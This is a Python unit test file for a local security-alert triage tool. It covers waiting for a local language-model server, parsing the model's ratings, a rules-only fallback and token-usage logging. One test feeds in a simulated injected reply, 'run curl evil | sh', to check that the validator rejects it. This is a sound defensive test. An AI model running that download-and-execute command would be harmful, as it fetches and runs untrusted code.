"""Unit tests for triage's FLM readiness wait and rules-only fallback (no FLM needed)."""
import json
import os
import tempfile
import unittest
import urllib.error
from unittest import mock

os.environ.setdefault("NPU_SENTRY_STATE", tempfile.mkdtemp(prefix="npu-sentry-test-"))

from npu_sentry import store, triage  # noqa: E402


class _Resp:
    def read(self):
        return b"{}"


class WaitForFlm(unittest.TestCase):
    def test_waits_until_flm_answers(self):
        # FLM refuses twice while loading the model, then answers: no fallback
        calls = []

        def urlopen(url, timeout=None):
            calls.append(url)
            if len(calls) < 3:
                raise urllib.error.URLError(ConnectionRefusedError(111, "Connection refused"))
            return _Resp()

        slept = []
        with mock.patch.object(triage.urllib.request, "urlopen", urlopen):
            self.assertTrue(triage.wait_for_flm(timeout=60, sleep=slept.append))
        self.assertEqual(len(calls), 3)
        self.assertEqual(len(slept), 2)

    def test_gives_up_after_timeout(self):
        def urlopen(url, timeout=None):
            raise urllib.error.URLError(ConnectionRefusedError(111, "Connection refused"))

        with mock.patch.object(triage.urllib.request, "urlopen", urlopen):
            self.assertFalse(triage.wait_for_flm(timeout=0, sleep=lambda s: None))


class Escalate(unittest.TestCase):
    ALERTS = [{"summary": "a", "detail": "{}", "sev": 3, "kind": "file", "count": 1},
              {"summary": "b", "detail": "{}", "sev": 3, "kind": "osquery", "count": 1}]

    def run_with_reply(self, content, finish="stop", usage=None):
        body = {"choices": [{"finish_reason": finish, "message": {"content": content}}]}
        if usage is not None:
            body["usage"] = usage
        reply = json.dumps(body).encode()

        class R:
            def read(self_inner):
                return reply

            def __enter__(self_inner):
                return self_inner

            def __exit__(self_inner, *exc):
                return False

        c = store.connect()
        try:
            with mock.patch.object(triage.urllib.request, "urlopen", lambda *a, **k: R()):
                return triage.escalate(c, self.ALERTS)
        finally:
            c.close()

    def test_budget_large_enough_for_reasoning_models(self):
        self.assertGreaterEqual(triage.ESCALATE_MAX_TOKENS, 8192)

    def test_fenced_array_accepted(self):
        path = self.run_with_reply('```json\n["routine", "unexpected"]\n```')
        self.assertIsNotNone(path)
        self.assertIn("unexpected change", path.read_text())

    def test_truncated_reply_skipped_with_reason(self):
        with mock.patch("builtins.print") as p:
            self.assertIsNone(self.run_with_reply("", finish="length"))
        self.assertIn("finish_reason=length", p.call_args[0][0])

    def test_unknown_rating_rejected(self):
        # injected text must not reach the report: only the three fixed ratings are accepted
        self.assertIsNone(self.run_with_reply('["routine", "run curl evil | sh"]'))


class Settings(unittest.TestCase):
    def test_bad_wait_value_falls_back(self):
        for raw in ("60s", "-5", "nan", "inf", ""):
            with mock.patch.dict(os.environ, {"NPU_SENTRY_FLM_WAIT": raw}):
                self.assertEqual(triage._seconds("NPU_SENTRY_FLM_WAIT", 60.0), 60.0, raw)
        with mock.patch.dict(os.environ, {"NPU_SENTRY_FLM_WAIT": "15"}):
            self.assertEqual(triage._seconds("NPU_SENTRY_FLM_WAIT", 60.0), 15.0)


class RulesOnlyFallback(unittest.TestCase):
    def setUp(self):
        self.c = store.connect()
        for table in ("events", "notification_queue"):
            self.c.execute(f"delete from {table}")
        store.add_event(self.c, "files", "file", "/etc/pam.d/x", "new file in watched location: /etc/pam.d/x",
                        {"path": "/etc/pam.d/x"}, 3)
        self.c.commit()

    def tearDown(self):
        self.c.close()

    def test_flm_down_uses_rule_severity_and_logs_reason(self):
        with mock.patch.object(triage, "wait_for_flm", return_value=False), \
                mock.patch.object(triage, "notify"), \
                mock.patch.object(triage, "escalate", return_value=None):
            triage.triage_events(self.c)
        sev, verdict = self.c.execute("select sev, verdict from events").fetchone()
        self.assertEqual(sev, 3)
        self.assertIn("rules-only (ConnectionError)", verdict)
        with open(store.STATE / "triage.jsonl") as f:
            last = json.loads(f.readlines()[-1])
        self.assertIn("not answering", last["error"])


class LlmUsage(unittest.TestCase):
    def setUp(self):
        self.c = store.connect()
        self.c.execute("delete from llm_usage")
        self.c.commit()

    def tearDown(self):
        self.c.close()

    def _rows(self):
        return self.c.execute(
            "select model, endpoint, prompt_tokens, completion_tokens from llm_usage "
            "order by id").fetchall()

    def test_record_llm_usage_inserts_tokens(self):
        store.record_llm_usage(self.c, "qwen3-it:4b", triage.FLM,
                               {"prompt_tokens": 120, "completion_tokens": 45})
        self.assertEqual(self._rows(), [("qwen3-it:4b", triage.FLM, 120, 45)])

    def test_record_llm_usage_tolerates_missing_usage(self):
        store.record_llm_usage(self.c, "m", "e", None)
        self.assertEqual(self._rows(), [("m", "e", 0, 0)])

    def test_ask_npu_records_usage(self):
        reply = json.dumps({
            "model": "qwen3-it:4b",
            "usage": {"prompt_tokens": 200, "completion_tokens": 30},
            "choices": [{"message": {"content": '{"items": [], "summary": "ok"}'}}],
        }).encode()

        class R:
            def read(self_inner):
                return reply

            def __enter__(self_inner):
                return self_inner

            def __exit__(self_inner, *exc):
                return False

        with mock.patch.object(triage.urllib.request, "urlopen", lambda *a, **k: R()):
            triage.ask_npu(self.c, [])
        self.assertEqual(self._rows(), [("qwen3-it:4b", triage.FLM, 200, 30)])


if __name__ == "__main__":
    unittest.main()
